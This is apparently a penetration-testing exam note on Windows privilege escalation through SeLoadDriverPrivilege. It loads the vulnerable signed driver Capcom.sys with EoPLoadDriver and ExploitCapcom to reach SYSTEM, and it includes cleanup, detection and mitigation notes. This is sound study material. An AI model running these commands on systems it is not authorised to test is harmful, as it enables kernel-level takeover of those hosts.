# 🚗 SeLoadDriverPrivilege
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** `whoami /priv` shows `SeLoadDriverPrivilege` (often on accounts in **Print Operators** or custom admin-delegation groups).
>
> **FLOW:** CONFIRM PRIV → STAGE A VULN SIGNED DRIVER (BYOVD) → REGISTER UNDER HKCU → `NTLoadDriver` → KERNEL R/W → SYSTEM
>
> **PRIMARY CHECKS:** `whoami /priv`, `EoPLoadDriver.exe`, `Capcom.sys`
>
> **GOAL:** Load a kernel driver as a non-admin and use a **vulnerable (but signed) driver** to execute code in the kernel → SYSTEM. This is a **Bring-Your-Own-Vulnerable-Driver (BYOVD)** technique.

> [!WARNING]
> **Reality check:** On a modern, patched 64-bit host this is often **blocked** — driver signature enforcement (DSE) requires signed drivers, and Microsoft's vulnerable-driver blocklist / HVCI kills the classic `Capcom.sys` path. Treat this as a **CTF / legacy / exam** technique and a thing to *recognize*, not your first reflex. If `SeImpersonate` or a service misconfig is also present, use those first.

---

## 🎯 OBJECTIVE
A user with `SeLoadDriverPrivilege` cannot normally load drivers through the Service Control Manager (that needs admin), **but** the `NTLoadDriver` API reads its driver config from a registry path the user controls under `HKEY_CURRENT_USER`. By pointing it at a known-vulnerable signed driver and then triggering that driver's bug, you get arbitrary kernel execution.

---

# 🔎 01 — DISCOVERY
```cmd
whoami /priv | findstr /i "SeLoadDriver"
```
> [!CHECK]
> - `SeLoadDriverPrivilege` present (Disabled is fine — `EoPLoadDriver` enables it).
> - 32-bit target, old build, or DSE/HVCI off → technique is viable.
> - Note the OS build: Capcom.sys works on older x64 before the blocklist.

---

# 🧭 02 — DECISION TREE
```text
            SeLoadDriverPrivilege present
                        │
                        ▼
             Is DSE/HVCI/blocklist enforced?
              │                         │
             NO                        YES
              │                         │
              ▼                         ▼
   Register vuln driver under    Prefer another lane
   HKCU, call NTLoadDriver       (SeImpersonate, service
              │                   misconfig, kernel CVE)
              ▼
   Trigger driver bug → kernel shellcode → SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector — EoPLoadDriver + Capcom.sys (classic)

### Stage
```text
Place on target:  EoPLoadDriver.exe , Capcom.sys , ExploitCapcom.exe (or your loader)
```
### EXPLOIT
```cmd
:: 1) register + load the driver (creates the HKCU key and calls NTLoadDriver)
EoPLoadDriver.exe System\CurrentControlSet\MyService C:\Temp\Capcom.sys

:: 2) trigger the vulnerable driver's IOCTL to run ring-0 shellcode → SYSTEM
ExploitCapcom.exe
```
### Manual registry route (what EoPLoadDriver automates)
```text
HKCU\System\CurrentControlSet\Services\<name>
   ImagePath = \??\C:\Temp\Capcom.sys   (REG_EXPAND_SZ)
   Type      = 1                        (kernel driver)
then call NtLoadDriver(\Registry\User\<SID>\System\CurrentControlSet\Services\<name>)
```

---

# 🧪 04 — VERIFICATION
```cmd
whoami            :: → nt authority\system
```
> [!SUCCESS]
> Kernel payload spawned a SYSTEM process / token-stole into your shell.

---

# 🧹 05 — CLEANUP
```cmd
:: unload / delete the service key you created
reg delete HKCU\System\CurrentControlSet\MyService /f
del C:\Temp\Capcom.sys C:\Temp\EoPLoadDriver.exe C:\Temp\ExploitCapcom.exe
```
> [!WARNING]
> A loaded malicious/vulnerable driver can destabilise the host (BSOD). Unload it and remove the registry key; note it in your report.

---

# 🗺️ 06 — EXAM MENTAL MODEL
```text
SeLoadDriver = "I can load a driver as non-admin via HKCU + NTLoadDriver"
→ load a SIGNED but VULNERABLE driver (BYOVD)
→ trigger its bug → kernel code exec → SYSTEM
Modern Windows: usually blocked (DSE/HVCI/blocklist) → recognise, then pivot.
```

---

# ⚡ 07 — QUICK REFERENCE
| Goal | Command |
| --- | --- |
| Confirm | `whoami /priv \| findstr /i SeLoadDriver` |
| Load driver | `EoPLoadDriver.exe System\CurrentControlSet\X C:\Temp\Capcom.sys` |
| Trigger | `ExploitCapcom.exe` |
| Cleanup | `reg delete HKCU\System\CurrentControlSet\X /f` |

---

# 🛡️ 08 — DEFENSIVE NOTES
| Attack Vector | Detection | Mitigation |
| --- | --- | --- |
| BYOVD via SeLoadDriver | New driver load events (Event ID 7045 / Sysmon 6); HKCU service keys | Remove `SeLoadDriverPrivilege` from non-admins; enable **HVCI** + Microsoft **vulnerable driver blocklist**; WDAC |

---

# 🧠 09 — MUST REMEMBER
> [!ABSTRACT]
> `SeLoadDriverPrivilege` is a **kernel on-ramp for non-admins** via the HKCU/`NTLoadDriver` quirk. The privilege is the bug; the driver you load is the weapon. On hardened modern Windows it's usually dead — but on exams/legacy it's a clean SYSTEM.

> [!TLDR]
> **1. `whoami /priv` SeLoadDriver → 2. register vuln signed driver under HKCU → 3. NTLoadDriver (EoPLoadDriver) → 4. trigger bug → 5. SYSTEM.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🎖️ 03_Privileges]] · [[🌽 16_Kernel]] · [[🖨️ Print-Ops]]
